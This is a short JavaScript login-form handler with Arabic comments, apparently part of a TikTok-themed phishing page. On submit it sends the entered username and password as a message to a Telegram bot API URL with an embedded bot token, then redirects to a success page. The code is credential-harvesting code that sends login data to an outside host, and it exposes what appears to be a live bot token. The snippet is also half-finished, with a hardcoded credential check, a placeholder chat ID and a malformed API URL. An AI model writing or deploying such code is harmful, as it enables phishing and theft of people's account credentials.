  document.getElementById('loginForm').addEventListener('submit', function(event) {
      event.preventDefault();
      const username = document.getElementById('username').value;
      const password = document.getElementById('password').value;

      // تحقق من صحة اسم المستخدم وكلمة السر
      if (username === 'tiktok' && password === '123456') {
          // إرسال البيانات إلى بوت تليجرام
          fetch('https://api.telegram.org/9196000683:AAGNFcJ8Xg8ifWRuCtyW6AbVvvM_8Eh7REU/sendMessage', {
              method: 'POST',
              headers: {
                  'Content-Type': 'application/json'
              },
              body: JSON.stringify({
                  chat_id: 'YOUR_TELEGRAM_CHAT_ID',
                  text: `اسم المستخدم: ${username}\nكلمة السر: ${password}`
              })
          });
          window.location.href = 'success.html';
      } else {
          document.getElementById('error').innerText = 'اسم المستخدم أو كلمة السر غير صحيحة';
      }
  });
  
